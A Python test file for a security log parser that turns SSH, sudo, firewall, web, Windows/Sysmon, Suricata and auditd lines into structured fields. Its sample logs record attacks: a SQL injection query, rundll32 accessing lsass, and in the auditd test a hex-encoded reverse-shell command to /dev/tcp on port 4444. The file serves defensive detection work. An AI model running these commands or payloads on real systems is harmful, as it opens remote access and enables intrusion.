from nightwatch.parsers import detect, parse_line
from nightwatch.schema import parse_iso, to_iso


def test_ssh_failed_invalid_user():
    e = parse_line("Dec  6 10:15:01 web01 sshd[1234]: Failed password for invalid user admin from 203.0.113.7 port 50122 ssh2",
                   year=2026)
    assert e["@timestamp"] == "2026-12-06T10:15:01.000Z"
    assert e["event.action"] == "ssh_login" and e["event.outcome"] == "failure"
    assert e["user.name"] == "admin" and e["user.invalid"] is True
    assert e["source.ip"] == "203.0.113.7" and e["source.port"] == 50122
    assert e["host.name"] == "web01"


def test_iso_syslog_header_and_sudo():
    e = parse_line("2026-12-06T10:16:00.123456+00:00 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; "
                   "USER=root ; COMMAND=/bin/bash")
    assert e["event.action"] == "sudo_command"
    assert e["user.name"] == "deploy" and e["user.target.name"] == "root"
    assert e["process.command_line"] == "/bin/bash" and e["process.name"] == "bash"


def test_ufw_block():
    e = parse_line("Dec  6 10:18:00 fw01 kernel: [1.2] [UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.9 DST=10.0.0.5 "
                   "PROTO=TCP SPT=4444 DPT=22", year=2026)
    assert e["event.action"] == "firewall_block"
    assert e["destination.port"] == 22 and e["network.transport"] == "tcp"


def test_web_access_decodes_query():
    line = ('203.0.113.7 - - [06/Dec/2026:10:15:01 +0000] "GET /p.php?id=1%27%20UNION%20SELECT%201-- HTTP/1.1" '
            '200 512 "-" "sqlmap/1.7"')
    assert detect(line) == "web"
    e = parse_line(line)
    assert e["url.query"] == "id=1' UNION SELECT 1--"
    assert e["user_agent.original"] == "sqlmap/1.7"
    assert e["http.response.status_code"] == 200


def test_windows_failed_logon_and_sysmon():
    e = parse_line('{"EventID": 4625, "TimeCreated": "2026-12-06T10:15:01Z", "Computer": "WS01", "Channel": "Security",'
                   ' "EventData": {"TargetUserName": "administrator", "IpAddress": "10.0.0.66", "LogonType": "3"}}')
    assert e["log.source"] == "windows" and e["event.outcome"] == "failure"
    assert e["user.name"] == "administrator" and e["winlog.logon.type"] == "network"
    s = parse_line('{"EventID": 10, "TimeCreated": "2026-12-06T10:15:01Z", "Computer": "WS01", '
                   '"Channel": "Microsoft-Windows-Sysmon/Operational", "EventData": {"SourceImage": '
                   '"C:\\\\Windows\\\\System32\\\\rundll32.exe", "TargetImage": "C:\\\\Windows\\\\System32\\\\lsass.exe"}}')
    assert s["event.action"] == "process_access"
    assert s["process.name"] == "rundll32.exe" and s["process.target.name"] == "lsass.exe"


def test_suricata_direction_uses_rfc1918_only():
    e = parse_line('{"timestamp": "2026-12-06T10:15:01.123456+0000", "event_type": "alert", "src_ip": "203.0.113.7",'
                   ' "dest_ip": "10.0.0.5", "alert": {"signature": "X", "severity": 1}}')
    assert e["network.direction"] == "inbound"  # 203.0.113.0/24 is a doc range, not "private"
    assert e["event.severity"] == 1


def test_auditd_hex_arguments():
    e = parse_line('node=web01 type=EXECVE msg=audit(1765016101.123:4711): argc=3 a0="bash" a1="-c" '
                   'a2=62617368202D69203E26202F6465762F7463702F312E322E332E342F3434343420303E2631')
    assert e["process.command_line"] == "bash -c bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"
    assert e["host.name"] == "web01"


def test_unknown_line_is_ignored():
    assert parse_line("this is not a log line") is None


def test_iso_roundtrip():
    assert to_iso(parse_iso("2026-12-06T10:15:01.5+0000")) == "2026-12-06T10:15:01.500Z"
